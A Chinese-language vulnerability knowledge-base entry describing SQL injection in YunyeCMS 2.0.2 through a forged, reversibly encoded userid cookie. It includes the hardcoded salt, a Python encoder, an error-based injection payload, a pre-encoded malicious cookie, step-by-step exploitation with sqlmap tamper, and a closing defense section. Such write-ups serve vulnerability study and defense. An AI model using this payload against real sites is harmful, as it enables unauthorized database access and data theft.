---
id: web-generic-sqli-yunyecms-cookie-userid-forgery-frontend-injection
title: YunyeCMS 2.0.2 前台加密 Cookie userid 可伪造：解码后拼入 SQL 数字上下文报错注入（含 sqlmap tamper）
type: scenario
domain: web
path: web/generic/sqli
technique: yunyecms-cookie-userid-forgery-frontend-sqli
tags:
- web
- sqli
- cookie
- forgery
- php
- cms
- tamper
cve: []
affected_versions: 2.0.2
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1211
  verified_at: '2026-12-14T04:03:46+08:00'
  notes: 已对照原文全文与 21 张图片核对：YUNYECMS_userid Cookie 用硬编码盐 strencode/strdecode 私有算法编码（外层 base64+md5 8..18 位+sha1 前 35 位），解码得 userid=9，按同算法编码 9 and extractvalue(...)# 注入，customform 中 userid 无引号拼入 where 经 pagelist→GetCount execute 报错回显，Burp 与自定义 sqlmap tamper 截图均一致；affected_versions 2.0.2 为原文明确版本。
url: /docs/web/generic/sqli/web-generic-sqli-yunyecms-cookie-userid-forgery-frontend-injection/
draft: false
kb_aliases:
- YUNYECMS_userid 伪造
- 私有 Cookie 编码算法逆向
- yunyecms_strdecode
- 加密参数 SQL 注入
- sqlmap tamper 编码 payload
---

## 一句话结论

YunyeCMS 2.0.2 前台把用户身份放在 `YUNYECMS_userid` Cookie 里，用硬编码盐的私有算法 `base64(substr(md5(salt),8,18) + base64(明文) + substr(sha1(salt),0,35))` 编码；该算法完全可逆、盐写死在代码里，攻击者解出 userid 后把注入 payload 按同一算法编码回 Cookie，服务端解码并 `usafestr` 后直接拼进 `where userid={$userid}` 数字上下文，经 `pagelist → GetCount` 执行造成报错注入；配合同算法的 sqlmap tamper 可全自动跑数据。

## 原理

- `yunyecms_strencode`/`yunyecms_strdecode` 是一对对称的私有编码函数：外层 base64，内部为 `md5(salt)` 的 8..18 位 + 明文的 base64 + `sha1(salt)` 的前 35 位；salt 硬编码为 `~^y#u%n$y^e*c%m^s^~`。知道算法即可任意编码/解码，Cookie 只是混淆而非认证。
- 前台自定义表单（customform）从 Cookie 取 `userid`：`$userid = usafestr(yunyecms_strdecode(ugetcookie("userid")))`，随后 `$where = " where userid={$userid} "`。
- `usafestr` 并不处理 SQL 拼接；且 `userid` 处于数字上下文（无引号包裹），payload 不需要闭合引号即可成立：`9 and extractvalue(1,concat(0x7e,(select @@version),0x7e))#`。
- `$where` 被 `pagelist()` 拼进 `select count(*) from ...` 后交给 `GetCount()` 直接 `execute()`，数据库报错（如 `XPATH syntax error`）随页面回显，形成报错注入。
- 自动化时把 sqlmap 的 payload 用同一 strencode 编码再发送（自定义 tamper），即可正常注入加密参数。

## 触发条件

- 目标为 YunyeCMS 2.0.2（前台会员/自定义表单页面可访问）。
- `YUNYECMS_userid` Cookie 参与 SQL 拼接（customform 等读取该 Cookie 的入口）。
- 应用回显数据库错误或存在可盲注/时间盲注的响应差异。

## 利用步骤

1. 从请求 Cookie 中取出 `YUNYECMS_userid`，按 strencode/strdecode 算法解密，确认明文（原文为 `9`）。
2. 把注入 payload 与明文拼接后用同一算法编码回 Cookie，例如 `9 and extractvalue(1,concat(0x7e,(select @@version),0x7e))#`。
3. 请求前台入口（如 `index.php?a=myinfo&c=member&m=member`），从页面错误信息读取数据。
4. 编写 sqlmap tamper 对每个 payload 重新编码，配合 `--level 3 --risk 3 --tamper ...` 自动化注入。

## PoC

核心编码算法（Python 等价实现）：

```python
import base64, hashlib
SALT = b'~^y#u%n$y^e*c%m^s^~'
def encode(s):
    return base64.b64encode(hashlib.md5(SALT).hexdigest()[8:18].encode()
                            + base64.b64encode(s.encode())
                            + hashlib.sha1(SALT).hexdigest()[0:35].encode())
```

注入 payload（解码后为 `9 and extractvalue(...)#`）：

```text
9 and extractvalue(1,concat(0x7e,(select @@version),0x7e))#
```

编码后的 Cookie（原文示例）：

```text
YUNYECMS_userid=YmM0OWM5ZWY1ODk5ZGRkNzM0T1NjZ1lXNWtJSE5sWldWd0tEVXA4ZDdlNzk5NTliNDQyYTI1ZDE0ZWUzODZmZDI4MzY5OTM0YQ==
```

## 变体与关联

- 入口变体：customform 之外，任何读取 `YUNYECMS_userid` 并拼 SQL 的前台功能都可能复用该 Cookie 伪造。
- 编码变体：同类"私有 base64+哈希包裹、盐硬编码"的 Cookie 混淆都可用相同思路逆向并写 tamper。
- 关联：[[web-generic-sqli-yunyecms-admin-edit-partial-filter-id-injection]]（同 CMS 后台注入）；[[web-generic-sqli-error-based-extraction]]（报错注入函数选型）；[[web-generic-auth-emlog-authkey-mt-seed-cookie-forgery]]（Cookie 伪造思路）。
- 边界：原文版本 2.0.2，官方后续版本已修复。

## 检测与防御

- 检测：Cookie 中出现超长 base64 且解码后可还原出 SQL 关键字；同一会话 userid 与业务身份不一致；数据库报错回显异常。
- 防御：身份使用服务端 Session 或带密钥的 HMAC 签名（密钥不入前端代码）；所有 SQL 参数化，数字参数 `intval` 强转；不要信任客户端 Cookie 中的身份字段；关闭生产环境错误回显。
